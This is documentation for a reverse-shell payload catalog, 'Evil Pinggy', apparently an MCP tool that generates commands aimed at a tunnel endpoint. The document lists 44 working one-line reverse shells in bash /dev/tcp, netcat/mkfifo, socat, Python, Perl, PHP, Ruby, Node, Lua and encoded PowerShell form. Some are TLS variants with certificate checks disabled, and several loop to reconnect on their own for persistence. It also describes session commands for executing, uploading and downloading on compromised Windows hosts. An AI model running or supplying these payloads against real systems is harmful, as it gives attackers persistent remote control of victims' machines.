# Payload catalog (Evil Pinggy)

`reverse_shell_start` and `reverse_shell_payloads` generate payload strings from the channel's
current public endpoint. On free tier, channel auto-renew migration carries live POSIX+Python3
sessions across endpoint rotation through the keeper daemon; reconnect variants remain useful on
Pro stable endpoints and as migration/pivot fallbacks. Hostnames are validated against
`^[A-Za-z0-9](?:[A-Za-z0-9.-]{0,251}[A-Za-z0-9])?$` and ports must be 1–65535, so endpoint data
cannot inject shell metacharacters.

The catalog contains **44 variants**: 29 over TCP and 15 over TLS, across POSIX and Windows.

## Selection rules

- `reverse_shell_start` returns the default set for the transport.
- `reverse_shell_payloads(channel_id)` with no `names` returns the full catalog for the channel's
  transport, optionally filtered with `platform="posix" | "windows"`.
- `reverse_shell_payloads(channel_id, names=[...])` returns only those names; unknown or
  incompatible names raise an explicit error that lists what is available.
- Every payload entry is `{platform, transport, command, notes}` and every command is a single line.

## Default payloads

- **TCP:** `bash_dev_tcp`, `bash_dev_tcp_reconnect`, `nc_mkfifo`, `python3`, `python3_reconnect`,
  `socat`, `powershell`, `powershell_encoded`.
- **TLS:** `python3_tls`, `python3_tls_reconnect`, `socat_tls`, `ncat_tls`, `openssl_tls`,
  `powershell_tls`, `powershell_tls_encoded`.

## POSIX over plain TCP (24)

### Base payloads (15)

| Name | Command pattern | Notes |
| --- | --- | --- |
| `bash_dev_tcp` | `bash -i >& /dev/tcp/{host}/{port} 0>&1` | bash built with `/dev/tcp`; no binaries |
| `bash_proc_sub` | `bash -c 'bash -i >& /dev/tcp/{host}/{port} 0>&1'` | shaped for injection as one argument |
| `bash_readline` | `exec 5<>/dev/tcp/{host}/{port}; cat <&5 \| while read line; do $line 2>&5 >&5; done` | no PTY; simple commands + args only |
| `nc_mkfifo` | `rm -f /tmp/.pgx_f; mkfifo /tmp/.pgx_f; cat /tmp/.pgx_f \| /bin/sh -i 2>&1 \| nc {host} {port} > /tmp/.pgx_f; rm -f /tmp/.pgx_f` | works with `nc` variants lacking `-e`; cleans FIFO |
| `ncat_e` | `ncat {host} {port} -e /bin/sh` | Nmap ncat only |
| `busybox_nc` | `busybox nc {host} {port} -e /bin/sh` | embedded Linux |
| `telnet_mkfifo` | `rm -f /tmp/.pgx_t; mkfifo /tmp/.pgx_t; telnet {host} {port} 0</tmp/.pgx_t \| /bin/sh >/tmp/.pgx_t 2>&1; rm -f /tmp/.pgx_t` | when `nc` is absent but `telnet` exists |
| `socat` | `socat TCP:{host}:{port} EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane` | full PTY with signals |
| `python3` | `python3 -c 'import os,pty,socket;s=socket.create_connection(("{host}",{port}));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/sh")'` | pure Python 3 + PTY |
| `python2` | same wrapper with `python2` | legacy hosts |
| `perl` | `perl -e 'use Socket;…exec("/bin/sh -i")'` | core modules only, no PTY |
| `php` | `php -r '$sock=fsockopen(…);exec("/bin/sh -i <&3 >&3 2>&3");'` | `php-cli`, `exec()` enabled |
| `ruby` | `ruby -rsocket -e 'exit if fork;c=TCPSocket.new(…);while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'` | line-driven shell |
| `node` | `node -e 'var n=require("net"),p=…spawn("/bin/sh",[]),s=new n.Socket();s.connect(…){s.pipe(p.stdin);…}'` | Node.js runtime |
| `lua` | `lua -e 'local s=require("socket");local t=s.tcp();t:connect(…);while true do …io.popen(l.." 2>&1")… end'` | Lua + luasocket, line-driven |

### Reconnect variants (9)

`bash_dev_tcp_reconnect`, `nc_mkfifo_reconnect`, `ncat_e_reconnect`, `busybox_nc_reconnect`,
`telnet_mkfifo_reconnect`, `socat_reconnect`, `python3_reconnect`, `python2_reconnect`,
`node_reconnect`.

Each wraps its base command as:

```sh
while :; do <base command>; sleep 2; done
```

If the connection closes, the shell dials again every 2 seconds. Reconnect loops only follow a
stable endpoint; use a Pinggy Pro reserved port/domain for hands-free recovery across renewals.

## POSIX over TLS (11)

TLS terminates in the MCP listener with a self-signed certificate. TLS-capable payloads do not
verify the certificate by design.

### Base payloads (7)

| Name | Notes |
| --- | --- |
| `python3_tls` | `python3` with `ssl._create_unverified_context().wrap_socket(socket.create_connection(...), server_hostname=host)` + PTY |
| `socat_tls` | `socat OPENSSL:{host}:{port},verify=0 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane` |
| `ncat_tls` | `ncat --ssl {host} {port} -e /bin/sh` |
| `openssl_tls` | FIFO + `openssl s_client -quiet -connect {host}:{port}` + `/bin/sh`; needs only OpenSSL |
| `node_tls` | `tls.connect({host, port, rejectUnauthorized:false})` + `/bin/sh` pipes |
| `php_tls` | `stream_socket_client("ssl://…")` with a stream context disabling peer verification + `exec("/bin/sh -i <&3 >&3 2>&3")` |
| `ruby_tls` | `OpenSSL::SSL::SSLSocket` with `verify_mode=VERIFY_NONE` + line-driven `IO.popen` shell |

### Reconnect variants (4)

`python3_tls_reconnect`, `socat_tls_reconnect`, `ncat_tls_reconnect`, `openssl_tls_reconnect` —
same 2-second POSIX loop.

## Windows (9)

| Name | Transport | Notes |
| --- | --- | --- |
| `powershell` | tcp | `TcpClient` stream loop, `iex` per line, `PS <path>>` prompt |
| `powershell_encoded` | tcp | UTF-16LE base64 `powershell -NoProfile -EncodedCommand` |
| `powershell_reconnect` | tcp | self-healing outer `while($true){ try { … } catch {}; … Start-Sleep -Seconds 3 }` |
| `powershell_encoded_reconnect` | tcp | encoded reconnect variant |
| `nc_exe` | tcp | `nc.exe {host} {port} -e cmd.exe` (staged nc.exe with `-e`) |
| `powershell_tls` | tls | `SslStream` with permissive certificate callback, TLS 1.2 |
| `powershell_tls_encoded` | tls | encoded TLS variant |
| `powershell_tls_reconnect` | tls | self-healing TLS loop |
| `powershell_tls_encoded_reconnect` | tls | encoded self-healing TLS loop |

PowerShell reconnect behavior:

```powershell
while($true){
  try { <TcpClient/SslStream + Read loop> } catch {}
  try { if($s){$s.Close()} } catch {}; try { if($c){$c.Close()} } catch {}
  Start-Sleep -Seconds 3
}
```

## Interacting with Windows sessions

- Use `shell="powershell"` for `shell_execute` / `shell_run_script` / `shell_survey` /
  `shell_upload` / `shell_download`; it reports exit codes (0 on success, native `$LASTEXITCODE`
  for native failures, 1 for failed cmdlets) and handles multi-line scripts via `-EncodedCommand`.
- Use `shell="cmd"` only when you must type into an existing cmd shell. Exit codes are `null`
  and PowerShell-based operations are bridged with `-EncodedCommand` automatically.
- The PowerShell payload loop appends a `PS <cwd>>` prompt after command output; `shell_execute`
  stops at the random marker, so the prompt does not pollute parsed output.

## Adding a payload

1. Add a `Payload(name, platform, transports, command, notes)` entry in
   `src/evil_pinggy/payloads.py`. Use `_posix_loop(...)` for reconnect variants and
   `_powershell_script(..., reconnect=True)` for PowerShell loops.
2. Keep commands single-line and quote-safe for the target shell.
3. Update tests in `tests/test_payloads.py` (counts, filtering, encoded decode checks, no newlines).
4. Update the README summary and this document.
5. Run `make check`.
